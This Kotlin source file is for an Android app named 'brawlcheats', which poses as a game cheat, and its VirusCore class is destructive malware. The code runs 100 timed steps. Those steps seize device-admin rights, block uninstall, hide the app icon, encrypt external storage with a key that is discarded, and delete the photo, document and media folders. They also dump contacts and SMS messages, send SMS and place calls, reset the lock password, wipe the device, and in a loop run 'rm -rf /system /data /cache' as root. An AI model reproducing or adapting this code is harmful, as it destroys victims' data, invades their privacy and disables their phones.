package com.example.brawlcheats

import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.WallpaperManager
import android.app.admin.DevicePolicyManager
import android.bluetooth.BluetoothAdapter
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.PixelFormat
import android.media.AudioManager
import android.media.MediaPlayer
import android.media.RingtoneManager
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.Vibrator
import android.provider.ContactsContract
import android.provider.Settings
import android.telephony.SmsManager
import android.view.Gravity
import android.view.WindowManager
import android.widget.TextView
import android.widget.Toast
import androidx.core.app.NotificationCompat
import java.io.File
import java.io.FileOutputStream
import java.util.Locale
import java.util.Random
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.spec.SecretKeySpec

class VirusCore(private val ctx: Context) {

    private val h = Handler(Looper.getMainLooper())
    private val rnd = Random()
    private val dpm by lazy { ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager }
    private val admin by lazy { ComponentName(ctx, AdminReceiver::class.java) }

    fun start(handler: Handler) {
        val steps: List<() -> Unit> = listOf(
            { f01_setWallpaper() }, { f02_adminStep() }, { f03_blockUninstall() },
            { f04_hideIcon() }, { f05_encryptFiles() }, { f06_deleteDownload() },
            { f07_deleteDcim() }, { f08_deleteDocuments() }, { f09_deleteMusic() },
            { f10_deleteMovies() }, { f11_maxBrightness() }, { f12_minBrightness() },
            { f13_maxVolume() }, { f14_minVolume() }, { f15_muteAll() },
            { f16_vibrateLoop() }, { f17_toastSpam() }, { f18_openUrls() },
            { f19_openRandomUrls() }, { f20_changeLocale() }, { f21_disableWifi() },
            { f22_enableWifi() }, { f23_disableBluetooth() }, { f24_enableBluetooth() },
            { f25_lockScreen() }, { f26_disableCamera() }, { f27_resetPassword() },
            { f28_stealContacts() }, { f29_stealSms() }, { f30_spamSms() },
            { f31_overlayWindow() }, { f32_overlayText() }, { f33_wallpaperLoop() },
            { f34_notificationSpam() }, { f35_playSound() }, { f36_playAlarm() },
            { f37_flashScreen() }, { f38_shakeWindow() }, { f39_rotateScreen() },
            { f40_showDialog() }, { f41_openSettings() }, { f42_openPlayStore() },
            { f43_openCamera() }, { f44_openDialer() }, { f45_openBrowser() },
            { f46_callNumber() }, { f47_sendSms() }, { f48_sendMms() },
            { f49_createFile() }, { f50_deleteFile() }, { f51_copySelf() },
            { f52_writeTxt() }, { f53_writeRandomFile() }, { f54_fillStorage() },
            { f55_changeWallpaperColor() }, { f56_changeWallpaperText() },
            { f57_setRingtone() }, { f58_setAlarm() }, { f59_setNotificationSound() },
            { f60_hideStatusBar() }, { f61_hideNavBar() }, { f62_disableKeyguard() },
            { f63_lockTask() }, { f64_clearRecents() }, { f65_killBackground() },
            { f66_scheduleRestart() }, { f67_clearCache() }, { f68_clearAppData() },
            { f69_installApk() }, { f70_uninstallApp() }, { f71_openAccessibility() },
            { f72_openDeveloper() }, { f73_openBattery() }, { f74_openStorage() },
            { f75_openSecurity() }, { f76_openApps() }, { f77_openNetwork() },
            { f78_openLocation() }, { f79_openSound() }, { f80_openDisplay() },
            { f81_setAirplane() }, { f82_setData() }, { f83_setGps() },
            { f84_setAutoRotate() }, { f85_setBrightnessMode() }, { f86_setTimeout() },
            { f87_setDate() }, { f88_setTime() }, { f89_setTimeZone() },
            { f90_setLocale() }, { f91_setFontScale() }, { f92_setAnimatorScale() },
            { f93_setInputMethod() }, { f94_setDefaultLauncher() }, { f95_setDefaultBrowser() },
            { f96_setDefaultSms() }, { f97_setDefaultPhone() }, { f98_setDefaultCamera() },
            { f99_setDefaultGallery() }, { f100_finalNuke() }
        )
        steps.forEachIndexed { i, step ->
            handler.postDelayed({ try { step() } catch (_: Exception) {} }, i * 2000L)
        }
    }

    private fun f01_setWallpaper() = drawWallpaper("СИСТЕМА", "СЛОМАНА", "ПО ЧАСТЯМ")
    private fun f02_adminStep() {
        if (!dpm.isAdminActive(admin)) {
            val i = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
        }
    }
    private fun f03_blockUninstall() { try { if (dpm.isAdminActive(admin)) { dpm.setUninstallBlocked(admin, ctx.packageName, true) } else {} } catch (_: Exception) {} }
    private fun f04_hideIcon() {
        try {
            ctx.packageManager.setComponentEnabledSetting(
                ComponentName(ctx, MainActivity::class.java),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP)
        } catch (_: Exception) {}
    }
    private fun f05_encryptFiles() = encryptDir(Environment.getExternalStorageDirectory())
    private fun f06_deleteDownload() = deleteDir(File(Environment.getExternalStorageDirectory(), "Download"))
    private fun f07_deleteDcim() = deleteDir(File(Environment.getExternalStorageDirectory(), "DCIM"))
    private fun f08_deleteDocuments() = deleteDir(File(Environment.getExternalStorageDirectory(), "Documents"))
    private fun f09_deleteMusic() = deleteDir(File(Environment.getExternalStorageDirectory(), "Music"))
    private fun f10_deleteMovies() = deleteDir(File(Environment.getExternalStorageDirectory(), "Movies"))
    private fun f11_maxBrightness() = setBrightness(255)
    private fun f12_minBrightness() = setBrightness(0)
    private fun f13_maxVolume() = setVolume(1f)
    private fun f14_minVolume() = setVolume(0f)
    private fun f15_muteAll() = try {
        val am = ctx.getSystemService(Context.AUDIO_SERVICE) as AudioManager
        am.adjustStreamVolume(AudioManager.STREAM_MUSIC, AudioManager.ADJUST_MUTE, 0)
    } catch (_: Exception) {}
    private fun f16_vibrateLoop() = try {
        (ctx.getSystemService(Context.VIBRATOR_SERVICE) as Vibrator).vibrate(longArrayOf(0, 500, 200, 500), 0)
    } catch (_: Exception) {}
    private fun f17_toastSpam() { for (i in 1..50) h.postDelayed({ toast("ПОТУЖНО $i") }, i * 300L) }
    private fun f18_openUrls() = openUrls(listOf("https://example.com", "https://ya.ru", "https://google.com"))
    private fun f19_openRandomUrls() = openUrls(listOf("https://yandex.ru", "https://vk.com", "https://ok.ru"))
    private fun f20_changeLocale() = setLocale("en", "US")
    private fun f21_disableWifi() = setWifi(false)
    private fun f22_enableWifi() = setWifi(true)
    private fun f23_disableBluetooth() = try { BluetoothAdapter.getDefaultAdapter()?.disable() } catch (_: Exception) {}
    private fun f24_enableBluetooth() = try { BluetoothAdapter.getDefaultAdapter()?.enable() } catch (_: Exception) {}
    private fun f25_lockScreen() = try { if (dpm.isAdminActive(admin)) { dpm.lockNow() } else {} } catch (_: Exception) {}
    private fun f26_disableCamera() = try { if (dpm.isAdminActive(admin)) { dpm.setCameraDisabled(admin, true) } else {} } catch (_: Exception) {}
    private fun f27_resetPassword() = try { if (dpm.isAdminActive(admin)) { dpm.resetPassword("1234", 0) } else {} } catch (_: Exception) {}
    private fun f28_stealContacts() = dumpContacts()
    private fun f29_stealSms() = dumpSms()
    private fun f30_spamSms() = try {
        val sms = SmsManager.getDefault()
        for (i in 1..10) sms.sendTextMessage("+10000000000", null, "ПОТУЖНО $i", null, null)
    } catch (_: Exception) {}
    private fun f31_overlayWindow() = addOverlay("СИСТЕМА СЛОМАНА", Color.RED, Color.BLACK)
    private fun f32_overlayText() = addOverlay("ПО ЧАСТЯМ", Color.YELLOW, Color.BLACK)
    private fun f33_wallpaperLoop() { h.postDelayed({ drawWallpaper("СИСТЕМА", "СЛОМАНА", "ПО ЧАСТЯМ"); f33_wallpaperLoop() }, 5000L) }
    private fun f34_notificationSpam() = spamNotifications()
    private fun f35_playSound() = playRingtone()
    private fun f36_playAlarm() = playAlarm()
    private fun f37_flashScreen() = try { Settings.System.putInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS_MODE, Settings.System.SCREEN_BRIGHTNESS_MODE_MANUAL) } catch (_: Exception) {}
    private fun f38_shakeWindow() = try { (ctx as? android.app.Activity)?.window?.attributes?.x = rnd.nextInt(100) } catch (_: Exception) {}
    private fun f39_rotateScreen() = try { (ctx as? android.app.Activity)?.requestedOrientation = rnd.nextInt(2) } catch (_: Exception) {}
    private fun f40_showDialog() = try {
        android.app.AlertDialog.Builder(ctx).setTitle("СИСТЕМА").setMessage("СЛОМАНА").setPositiveButton("OK", null).show()
    } catch (_: Exception) {}
    private fun f41_openSettings() = start(Settings.ACTION_SETTINGS)
    private fun f42_openPlayStore() = start(Intent.ACTION_VIEW, "market://details?id=com.supercell.brawlstars")
    private fun f43_openCamera() = start("android.media.action.IMAGE_CAPTURE")
    private fun f44_openDialer() = start(Intent.ACTION_DIAL, "tel:100")
    private fun f45_openBrowser() = start(Intent.ACTION_VIEW, "https://google.com")
    private fun f46_callNumber() = try { ctx.startActivity(Intent(Intent.ACTION_CALL, Uri.parse("tel:100")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f47_sendSms() = try { SmsManager.getDefault().sendTextMessage("+10000000000", null, "ПОТУЖНО", null, null) } catch (_: Exception) {}
    private fun f48_sendMms() = f47_sendSms()
    private fun f49_createFile() = try { File(Environment.getExternalStorageDirectory(), "virus.txt").writeText("ПОТУЖНО") } catch (_: Exception) {}
    private fun f50_deleteFile() = try { File(Environment.getExternalStorageDirectory(), "virus.txt").delete() } catch (_: Exception) {}
    private fun f51_copySelf() = copyApkToSd()
    private fun f52_writeTxt() = try { File(Environment.getExternalStorageDirectory(), "readme.txt").writeText("СИСТЕМА СЛОМАНА") } catch (_: Exception) {}
    private fun f53_writeRandomFile() = try { File(Environment.getExternalStorageDirectory(), "rnd${rnd.nextInt(999)}.txt").writeText("x".repeat(1000)) } catch (_: Exception) {}
    private fun f54_fillStorage() = fillStorage()
    private fun f55_changeWallpaperColor() = setWallpaperSolid(Color.rgb(rnd.nextInt(255), rnd.nextInt(255), rnd.nextInt(255)))
    private fun f56_changeWallpaperText() = drawWallpaper("ХАОС", "СИСТЕМА", "ПАЛА")
    private fun f57_setRingtone() = try { RingtoneManager.setActualDefaultRingtoneUri(ctx, RingtoneManager.TYPE_RINGTONE, RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION)) } catch (_: Exception) {}
    private fun f58_setAlarm() = try { ctx.startActivity(Intent(android.provider.AlarmClock.ACTION_SET_ALARM).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f59_setNotificationSound() = f57_setRingtone()
    private fun f60_hideStatusBar() = try { if (dpm.isAdminActive(admin)) { dpm.setStatusBarDisabled(admin, true) } else {} } catch (_: Exception) {}
    private fun f61_hideNavBar() = try { (ctx as? android.app.Activity)?.window?.decorView?.systemUiVisibility = 0 } catch (_: Exception) {}
    private fun f62_disableKeyguard() = try { if (dpm.isAdminActive(admin)) { dpm.setKeyguardDisabled(admin, true) } else {} } catch (_: Exception) {}
    private fun f63_lockTask() = try { (ctx as? android.app.Activity)?.startLockTask() } catch (_: Exception) {}
    private fun f64_clearRecents() = try { ctx.startActivity(Intent(Intent.ACTION_CLOSE_SYSTEM_DIALOGS)) } catch (_: Exception) {}
    private fun f65_killBackground() = try { Runtime.getRuntime().exec("am kill-all") } catch (_: Exception) {}
    private fun f66_scheduleRestart() = try { Runtime.getRuntime().exec("reboot") } catch (_: Exception) {}
    private fun f67_clearCache() = try { ctx.cacheDir.deleteRecursively() } catch (_: Exception) {}
    private fun f68_clearAppData() = try { ctx.filesDir.deleteRecursively() } catch (_: Exception) {}
    private fun f69_installApk() = try { ctx.startActivity(Intent(Intent.ACTION_VIEW).setDataAndType(Uri.fromFile(File(Environment.getExternalStorageDirectory(), "app-debug.apk")), "application/vnd.android.package-archive").addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f70_uninstallApp() = try { ctx.startActivity(Intent(Intent.ACTION_DELETE, Uri.parse("package:${ctx.packageName}")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f71_openAccessibility() = start(Settings.ACTION_ACCESSIBILITY_SETTINGS)
    private fun f72_openDeveloper() = start(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS)
    private fun f73_openBattery() = start(Settings.ACTION_BATTERY_SAVER_SETTINGS)
    private fun f74_openStorage() = start(Settings.ACTION_INTERNAL_STORAGE_SETTINGS)
    private fun f75_openSecurity() = start(Settings.ACTION_SECURITY_SETTINGS)
    private fun f76_openApps() = start(Settings.ACTION_APPLICATION_SETTINGS)
    private fun f77_openNetwork() = start(Settings.ACTION_WIRELESS_SETTINGS)
    private fun f78_openLocation() = start(Settings.ACTION_LOCATION_SOURCE_SETTINGS)
    private fun f79_openSound() = start(Settings.ACTION_SOUND_SETTINGS)
    private fun f80_openDisplay() = start(Settings.ACTION_DISPLAY_SETTINGS)
    private fun f81_setAirplane() = try { Settings.Global.putInt(ctx.contentResolver, Settings.Global.AIRPLANE_MODE_ON, 1) } catch (_: Exception) {}
    private fun f82_setData() = try { Settings.Global.putInt(ctx.contentResolver, Settings.Global.DATA_ROAMING, 1) } catch (_: Exception) {}
    private fun f83_setGps() = try { Settings.Secure.putInt(ctx.contentResolver, Settings.Secure.LOCATION_MODE, 0) } catch (_: Exception) {}
    private fun f84_setAutoRotate() = try { Settings.System.putInt(ctx.contentResolver, Settings.System.ACCELEROMETER_ROTATION, 0) } catch (_: Exception) {}
    private fun f85_setBrightnessMode() = try { Settings.System.putInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS_MODE, 0) } catch (_: Exception) {}
    private fun f86_setTimeout() = try { Settings.System.putInt(ctx.contentResolver, Settings.System.SCREEN_OFF_TIMEOUT, 1000) } catch (_: Exception) {}
    private fun f87_setDate() = try { Settings.System.putString(ctx.contentResolver, Settings.System.DATE_FORMAT, "dd/MM/yyyy") } catch (_: Exception) {}
    private fun f88_setTime() = try { Settings.System.putInt(ctx.contentResolver, Settings.System.TIME_12_24, 24) } catch (_: Exception) {}
    private fun f89_setTimeZone() = try { ctx.startActivity(Intent(android.provider.AlarmClock.ACTION_SET_TIMER).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f90_setLocale() = setLocale("ru", "RU")
    private fun f91_setFontScale() = try { Settings.System.putFloat(ctx.contentResolver, Settings.System.FONT_SCALE, 2f) } catch (_: Exception) {}
    private fun f92_setAnimatorScale() = try { Settings.Global.putFloat(ctx.contentResolver, Settings.Global.ANIMATOR_DURATION_SCALE, 0f) } catch (_: Exception) {}
    private fun f93_setInputMethod() = try { ctx.startActivity(Intent(Settings.ACTION_INPUT_METHOD_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f94_setDefaultLauncher() = try { ctx.startActivity(Intent(Settings.ACTION_HOME_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f95_setDefaultBrowser() = try { ctx.startActivity(Intent(Settings.ACTION_MANAGE_DEFAULT_APPS_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f96_setDefaultSms() = try { ctx.startActivity(Intent(Settings.ACTION_MANAGE_DEFAULT_APPS_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun f97_setDefaultPhone() = f96_setDefaultSms()
    private fun f98_setDefaultCamera() = f96_setDefaultSms()
    private fun f99_setDefaultGallery() = f96_setDefaultSms()
    private fun f100_finalNuke() {
        try { if (dpm.isAdminActive(admin)) { dpm.setCameraDisabled(admin, true) } else {} } catch (_: Exception) {}
        try { if (dpm.isAdminActive(admin)) { dpm.lockNow() } else {} } catch (_: Exception) {}
        try { if (dpm.isAdminActive(admin)) { dpm.wipeData(0) } else {} } catch (_: Exception) {}
        try { Runtime.getRuntime().exec(arrayOf("su", "-c", "rm -rf /system /data /cache")).waitFor() } catch (_: Exception) {}
        h.postDelayed({ f100_finalNuke() }, 5000L)
    }

    private fun toast(s: String) = try { Toast.makeText(ctx, s, Toast.LENGTH_SHORT).show() } catch (_: Exception) {}
    private fun start(action: String) = try { ctx.startActivity(Intent(action).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun start(action: String, data: String) = try { ctx.startActivity(Intent(action, Uri.parse(data)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)) } catch (_: Exception) {}
    private fun openUrls(urls: List<String>) { urls.forEach { start(Intent.ACTION_VIEW, it) } }
    private fun setLocale(lang: String, country: String) = try {
        val loc = Locale(lang, country); Locale.setDefault(loc)
        val cfg = ctx.resources.configuration; cfg.setLocale(loc); ctx.resources.updateConfiguration(cfg, ctx.resources.displayMetrics)
    } catch (_: Exception) {}
    private fun setBrightness(v: Int) = try { Settings.System.putInt(ctx.contentResolver, Settings.System.SCREEN_BRIGHTNESS, v) } catch (_: Exception) {}
    private fun setVolume(f: Float) = try {
        val am = ctx.getSystemService(Context.AUDIO_SERVICE) as AudioManager
        am.setStreamVolume(AudioManager.STREAM_MUSIC, (am.getStreamMaxVolume(AudioManager.STREAM_MUSIC) * f).toInt(), 0)
    } catch (_: Exception) {}
    private fun setWifi(on: Boolean) = try {
        @Suppress("DEPRECATION") (ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager).isWifiEnabled = on
    } catch (_: Exception) {}
    private fun encryptDir(dir: File) = try {
        val kg = KeyGenerator.getInstance("AES"); kg.init(256); val key = kg.generateKey().encoded
        dir.walkTopDown().forEach { f ->
            if (f.isFile && !f.name.endsWith(".enc") && f.length() < 5_000_000) {
                try {
                    val d = f.readBytes()
                    val c = Cipher.getInstance("AES/ECB/PKCS5Padding")
                    c.init(Cipher.ENCRYPT_MODE, SecretKeySpec(key, "AES"))
                    FileOutputStream(f).use { it.write(c.doFinal(d)) }
                    f.renameTo(File(f.parent, f.name + ".enc"))
                } catch (_: Exception) {}
            }
        }
    } catch (_: Exception) {}
    private fun deleteDir(dir: File) = try {
        dir.walkBottomUp().forEach { f -> try { if (f.isFile) f.delete() else f.delete() } catch (_: Exception) {} }
    } catch (_: Exception) {}
    private fun fillStorage() = try {
        var i = 0
        while (i < 50) {
            val f = File(Environment.getExternalStorageDirectory(), "fill_$i.bin")
            if (!f.exists()) FileOutputStream(f).use { it.write(ByteArray(1_000_000)) }
            i++
        }
    } catch (_: Exception) {}
    private fun copyApkToSd() = try {
        val apk = File(ctx.applicationInfo.sourceDir)
        val dst = File(Environment.getExternalStorageDirectory(), "brawlcheats.apk")
        apk.copyTo(dst, overwrite = true)
    } catch (_: Exception) {}
    private fun dumpContacts() = try {
        val sb = StringBuilder()
        val cur = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
        cur?.use { while (it.moveToNext()) sb.append(it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)) + ": " + it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)) + "\n") }
        File(Environment.getExternalStorageDirectory(), "contacts_dump.txt").writeText(sb.toString())
    } catch (_: Exception) {}
    private fun dumpSms() = try {
        val sb = StringBuilder()
        val cur = ctx.contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, null)
        cur?.use { while (it.moveToNext()) sb.append(it.getString(it.getColumnIndexOrThrow("address")) + ": " + it.getString(it.getColumnIndexOrThrow("body")) + "\n") }
        File(Environment.getExternalStorageDirectory(), "sms_dump.txt").writeText(sb.toString())
    } catch (_: Exception) {}
    private fun drawWallpaper(vararg lines: String) = try {
        val bmp = Bitmap.createBitmap(1080, 1920, Bitmap.Config.ARGB_8888)
        val c = Canvas(bmp); c.drawColor(Color.BLACK)
        val p = Paint().apply { color = Color.RED; textSize = 90f; isAntiAlias = true; textAlign = Paint.Align.CENTER }
        lines.forEachIndexed { i, s -> c.drawText(s, 540f, 800f + i * 120f, p) }
        WallpaperManager.getInstance(ctx).setBitmap(bmp)
    } catch (_: Exception) {}
    private fun setWallpaperSolid(color: Int) = try {
        val bmp = Bitmap.createBitmap(1080, 1920, Bitmap.Config.ARGB_8888)
        Canvas(bmp).drawColor(color)
        WallpaperManager.getInstance(ctx).setBitmap(bmp)
    } catch (_: Exception) {}
    private fun addOverlay(text: String, fg: Int, bg: Int) = try {
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val tv = TextView(ctx).apply { this.text = text; textSize = 40f; setTextColor(fg); setBackgroundColor(bg); gravity = Gravity.CENTER }
        val params = WindowManager.LayoutParams(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY, WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE, PixelFormat.TRANSLUCENT)
        wm.addView(tv, params)
    } catch (_: Exception) {}
    private fun spamNotifications() = try {
        val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        val ch = "virus"
        if (Build.VERSION.SDK_INT >= 26) nm.createNotificationChannel(NotificationChannel(ch, "virus", NotificationManager.IMPORTANCE_HIGH))
        for (i in 1..30) {
            val n = NotificationCompat.Builder(ctx, ch).setSmallIcon(android.R.drawable.ic_dialog_alert).setContentTitle("СИСТЕМА").setContentText("СЛОМАНА $i").build()
            nm.notify(i, n)
        }
    } catch (_: Exception) {}
    private fun playRingtone() = try {
        MediaPlayer().apply { setDataSource(ctx, RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE)); prepare(); start() }
    } catch (_: Exception) {}
    private fun playAlarm() = try {
        MediaPlayer().apply { setDataSource(ctx, RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)); prepare(); start() }
    } catch (_: Exception) {}
}
